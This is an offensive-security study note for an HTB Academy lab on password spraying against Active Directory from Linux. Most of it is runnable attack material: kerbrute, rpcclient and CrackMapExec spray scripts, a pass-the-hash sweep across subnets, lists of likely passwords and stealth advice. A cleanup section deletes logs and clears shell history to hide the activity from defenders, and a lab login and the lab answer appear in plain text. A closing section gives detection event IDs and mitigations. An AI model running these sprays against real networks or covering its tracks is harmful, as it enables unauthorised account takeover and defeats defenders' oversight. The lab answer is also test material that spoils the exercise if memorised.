# Internal Password Spraying — Linux Active Directory Reconnaissance
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** Operating from a Linux attack host with a validated list of domain usernames, needing to discover valid credentials without triggering mass account lockouts.
>
> **FLOW:** ENUMERATE POLICY → PREPARE USER LIST → SELECT TOOL (Kerbrute/rpcclient/CME) → EXECUTE SPRAY → VALIDATE → PIVOT
>
> **PRIMARY CHECKS:** Domain lockout threshold → `enum4linux` / `kerbrute` user enumeration → `--local-auth` (for local admin spraying)
>
> **GOAL:** Securely and systematically test common passwords against domain accounts, staying strictly below lockout thresholds to gain an initial authenticated foothold while evading defensive alerts.

---

## 🎯 OBJECTIVE

Execute intelligent, policy-aware password spraying attacks from a Linux environment. By leveraging tools like `Kerbrute`, `rpcclient`, and `CrackMapExec`, operators can maximize the probability of discovering valid credentials while utilizing built-in safety mechanisms (e.g., delay timers, near-lockout filtering) to prevent Denial of Service (DoS) via account lockouts.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# 1. Enumerate valid users via enum4linux (HTB Lab Method)
enum4linux -U 172.16.5.5 | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]" > validUsers.txt

# 2. Verify user list integrity
cat validUsers.txt
wc -l validUsers.txt

# 3. Alternative: Parse previous Kerbrute userenum output
grep "VALID USERNAME" kerbrute_output.txt | awk '{print $4}' | cut -d'@' -f1 > valid_users.txt
```

## Manual

### Policy & Context Analysis
- **Lockout Threshold:** Must identify the domain's lockout limit (typically 3–5 attempts) and observation window.
- **Password Policy:** Understand complexity requirements (e.g., 8 characters, 3/4 character types) to craft compliant, high-probability passwords.
- **Target Prioritization:** Avoid spraying high-value accounts (e.g., `administrator`, `krbtgt`) initially to reduce detection risk.

> [!CHECK]  
> **Common Effective Passwords (Policy Compliant):**
> - **Seasonal:** `Spring2024!`, `Summer2024!`, `Winter2024!`
> - **Company-Based:** `CompanyName1`, `CompanyName2024!`
> - **Standard Weak:** `Welcome1`, `Password1`, `Password123`, `Admin123`
> 
> *Note: `Welcome1` meets typical complexity (Uppercase + Lowercase + Number = 3/4 types).*

---

# 🧭 02 — DECISION TREE

```text
                     VALID USER LIST ACQUIRED
                          │
                          ▼
                 What is the primary operational constraint?
                    │           │           │
                 STEALTH      SPEED      COMPREHENSIVE
                    │           │           │
                    ▼           ▼           ▼
                Kerbrute     rpcclient   CrackMapExec
                (Kerberos)   (SMB/RPC)   (SMB + Validation)
                    │           │           │
                    └─────┬─────┴─────┬─────┘
                          ▼           ▼
                 Is the goal to spray DOMAIN users 
                 or LOCAL administrator hashes?
                    │           │
                 DOMAIN       LOCAL ADMIN
                    │           │
                    ▼           ▼
              Use above tools  crackmapexec smb 
              with delays      --local-auth SUBNET -u admin -H HASH
                    │           │
                    └─────┬─────┘
                          ▼
                 Monitor for SUCCESS indicators
                 (Authority Name, VALID LOGIN, [+])
                          │
                          ▼
                 Validate & Pivot to Lateral Movement
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Kerbrute (Recommended for Speed & Stealth)

> [!WHEN]  
> You need the fastest, stealthiest method with minimal event generation (Kerberos pre-auth failures are less noisy than SMB failures).

### EXPLOIT — Single Password
```bash
# Basic spray
kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 validUsers.txt Welcome1

# Save results to file
kerbrute passwordspray -d inlanefreight.local --dc 172.5.5 validUsers.txt Welcome1 -o spray_results.txt

# Verbose output
kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 validUsers.txt Welcome1 -v
```

### EXPLOIT — Multiple Passwords (With Lockout Delays)
```bash
#!/bin/bash
PASSWORDS=("Welcome1" "Password1" "Company123" "Spring2024")
USERLIST="validUsers.txt"
DOMAIN="inlanefreight.local"
DC="172.16.5.5"
DELAY=35  # Minutes between sprays (based on lockout policy)

for password in "${PASSWORDS[@]}"; do
    echo "[$(date)] Testing password: $password"
    kerbrute passwordspray -d $DOMAIN --dc $DC $USERLIST $password -o "spray_$password.txt"
    
    if grep -q "VALID LOGIN" "spray_$password.txt"; then
        echo "[SUCCESS] Found valid credentials with password: $password"
        grep "VALID LOGIN" "spray_$password.txt"
    fi
    
    if [ "$password" != "${PASSWORDS[-1]}" ]; then
        echo "[$(date)] Waiting $DELAY minutes before next spray..."
        sleep ${DELAY}m
    fi
done
```

---

## Attack Vector 2 — rpcclient (Bash Automation)

> [!WHEN]  
> Kerbrute is unavailable, and you need a reliable, scriptable method using native Linux tools. Success is indicated by `Authority Name` in the response.

### EXPLOIT — Bash One-Liner
```bash
for u in $(cat validUsers.txt); do 
    rpcclient -U "$u%Welcome1" -c "getusername;quit" 172.16.5.5 2>/dev/null | grep Authority
done
```

### EXPLOIT — Enhanced Script with Logging
```bash
#!/bin/bash
DC_IP="172.16.5.5"
USERLIST="validUsers.txt"
PASSWORD="Welcome1"
LOGFILE="spray_results_$(date +%Y%m%d_%H%M%S).log"

echo "[$(date)] Starting password spray against $DC_IP" | tee -a $LOGFILE

for user in $(cat $USERLIST); do
    result=$(rpcclient -U "$user%$PASSWORD" -c "getusername;quit" $DC_IP 2>/dev/null)
    if echo "$result" | grep -q "Authority"; then
        echo "[SUCCESS] $user:$PASSWORD" | tee -a $LOGFILE
        echo "$result" >> $LOGFILE
    fi
done
```

---

## Attack Vector 3 — CrackMapExec (SMB-Based Validation)

> [!WHEN]  
> You want immediate validation of credentials and built-in success filtering (`[+]`), accepting slightly higher detection risk (Event ID 4625/4648).

### EXPLOIT — Basic Spray
```bash
# Single password against user list (filter for successes)
crackmapexec smb 172.16.5.5 -u validUsers.txt -p Welcome1 | grep '\[+\]'
```

### EXPLOIT — Advanced Script with Auto-Validation
```bash
#!/bin/bash
DC_IP="172.16.5.5"
USERLIST="validUsers.txt"
PASSWORDS=("Welcome1" "Password123" "Company2024")
LOGFILE="cme_spray_$(date +%Y%m%d_%H%M%S).log"

for password in "${PASSWORDS[@]}"; do
    echo "[$(date)] Testing password: $password" | tee -a $LOGFILE
    result=$(crackmapexec smb $DC_IP -u $USERLIST -p "$password" 2>&1)
    echo "$result" >> $LOGFILE
    
    successes=$(echo "$result" | grep '\[+\]')
    if [ -n "$successes" ]; then
        echo "[SUCCESS] Found valid credentials:" | tee -a $LOGFILE
        echo "$successes" | tee -a $LOGFILE
        
        # Validate each successful credential individually
        echo "$successes" | while read -r line; do
            user=$(echo "$line" | grep -oP '\\[^\\]+\\K[^:]+')
            crackmapexec smb $DC_IP -u "$user" -p "$password" | tee -a $LOGFILE
        done
    fi
done
```

---

## Attack Vector 4 — Local Administrator Password Reuse (Pass-the-Hash)

> [!WHEN]  
> You have obtained a local administrator NTLM hash (e.g., from a compromised workstation) and want to pivot laterally across the subnet, exploiting gold image/template password reuse.

### EXPLOIT
```bash
# Spray local admin hash across subnet (prevents DOMAIN account lockouts)
crackmapexec smb --local-auth 172.16.5.0/23 -u administrator -H 88ad09182de639ccc6579eb0849751cf | grep '\[+\]'

# Comprehensive hunt across multiple subnets and common admin names
HASH="88ad09182de639ccc6579eb0849751cf"
SUBNETS=("172.16.5.0/24" "172.16.4.0/24")
ACCOUNTS=("administrator" "admin" "localadmin")

for subnet in "${SUBNETS[@]}"; do
    for account in "${ACCOUNTS[@]}"; do
        crackmapexec smb --local-auth $subnet -u $account -H $HASH --threads 50 | grep '\[+\]' | tee -a "local_admin_reuse.log"
    done
done
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question
*"Find the user account starting with the letter 's' that has the password `Welcome1`. Submit the username as your answer."*

### EXECUTE
```bash
# 1. Connect to Attack Host
ssh htb-student@10.129.54.201  # Password: HTB_@cademy_stdnt!

# 2. Gather User List
enum4linux -U 172.16.5.5 | grep "user:" | cut -f2 -d"[" | cut -f1 -d"]" > validUsers.txt

# 3. Execute Kerbrute Spray (Most Reliable)
kerbrute passwordspray -d inlanefreight.local --dc 172.16.5.5 validUsers.txt Welcome1
```

### EXPECTED OUTPUT
```text
[!] lab_adm@inlanefreight.local:Welcome1 - KDC_Error: KDC has no support for encryption type
[+] VALID LOGIN: sgage@inlanefreight.local:Welcome1
Done! Tested 21 logins (1 successes) in 0.061 seconds
```

> [!SUCCESS]  
> **Lab Answer:** `sgage`  
> **Validation:** `crackmapexec smb 172.16.5.5 -u sgage -p Welcome1` should return `[+] INLANEFREIGHT.LOCAL\sgage:Welcome1`.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Operational security requires removing artifacts of the password spray to avoid leaving evidence for defenders.

### Cleanup Procedures
```bash
# 1. Delete spray result files
rm -f spray_results.txt spray_*.txt cme_spray_*.log local_admin_reuse.log

# 2. Delete temporary user lists if generated dynamically
rm -f validUsers.txt valid_users.txt

# 3. Clear bash history
history -c && history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX PASSWORD SPRAYING WORKFLOW
│
├── 1. ENUMERATE USERS
│    └── enum4linux -U DC_IP | grep "user:" | cut ... > validUsers.txt
│
├── 2. SELECT TOOL
│    ├── Stealth/Speed → Kerbrute
│    ├── Native Scripting → rpcclient
│    └── SMB Validation → CrackMapExec
│
├── 3. EXECUTE SPRAY
│    ├── Single Password: kerbrute passwordspray ... Welcome1
│    ├── Multiple: Loop with sleep ${DELAY}m
│    └── Local Admin: crackmapexec smb --local-auth SUBNET -u admin -H HASH
│
├── 4. EXTRACT & VALIDATE
│    ├── grep "VALID LOGIN" or grep '\[+\]'
│    └── crackmapexec smb DC_IP -u forend -p Klmcargo2
│
└── 5. CLEANUP
     └── rm spray logs → clear history
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **Enum4linux Userlist** | `enum4linux -U DC_IP \| grep "user:" \| cut -f2 -d"[" \| cut -f1 -d"]" > users.txt` |
| **Kerbrute Spray** | `kerbrute passwordspray -d domain.local --dc DC_IP users.txt PASSWORD` |
| **rpcclient One-Liner** | `for u in $(cat users.txt); do rpcclient -U "$u%PASS" -c "getusername;quit" DC_IP \| grep Authority; done` |
| **CME Domain Spray** | `crackmapexec smb DC_IP -u users.txt -p PASSWORD \| grep '\[+\]'` |
| **CME Local Admin Spray** | `crackmapexec smb --local-auth SUBNET -u administrator -H NTLM_HASH \| grep '\[+\]'` |
| **Extract Kerbrute Success** | `grep "VALID LOGIN" output.txt \| awk '{print $4}' \| cut -d'@' -f1` |
| **Extract CME Success** | `grep '\[+\]' output.txt \| grep -oP '\\[^\\]+\\K[^:]+'` |
| **Extract rpcclient Success** | `grep "Authority Name" output.txt \| awk '{print $3}' \| cut -d',' -f1` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **SMB Password Spray** | **Event ID 4625**: Spike in failed logons from a single source IP across multiple usernames. | Implement progressive delays instead of hard lockouts; monitor for mass failure patterns. |
| **Kerberos Spray** | **Event ID 4771**: Kerberos pre-authentication failed. Indicates sophisticated attackers avoiding SMB. | Enable Kerberos operational logging; alert on high volumes of 4771 from non-DC sources. |
| **Local Admin Reuse** | **Event ID 4624 (Type 3)**: Successful network logon to multiple hosts using the same local SID. | Deploy LAPS (Local Administrator Password Solution) to randomize local admin passwords per host. |
| **Weak Passwords** | Successful logons following a spray attack. | Enforce password filters blocking dictionary words, seasons, and company names; mandate passphrases. |
| **Privilege Abuse** | Successful logon followed by immediate lateral movement or privilege escalation. | Implement Just-In-Time (JIT) access, network segmentation, and Privileged Access Management (PAM). |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "users have passwords."**
> 
> The vulnerability is **the human tendency to reuse weak, predictable passwords combined with the lack of intelligent, policy-aware detection that allows attackers to safely test those passwords at scale without triggering defensive lockouts.**

> [!TLDR]  
> **1. Enumerate users (`enum4linux`) → 2. Verify lockout policy → 3. Select tool (Kerbrute for stealth, CME for validation) → 4. Execute spray with delays → 5. Validate successes → 6. Clean up artifacts.**

> [!WARNING]  
> **Never blindly spray without understanding the lockout policy.** Mass account lockouts are a massive Indicator of Compromise (IoC) and can cause a Denial of Service (DoS) for the client. Always space attempts based on the lockout duration + buffer, and **never** target high-value administrative accounts during initial spraying phases. Use `--local-auth` in CME when spraying local administrator hashes to prevent accidental domain account lockouts.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

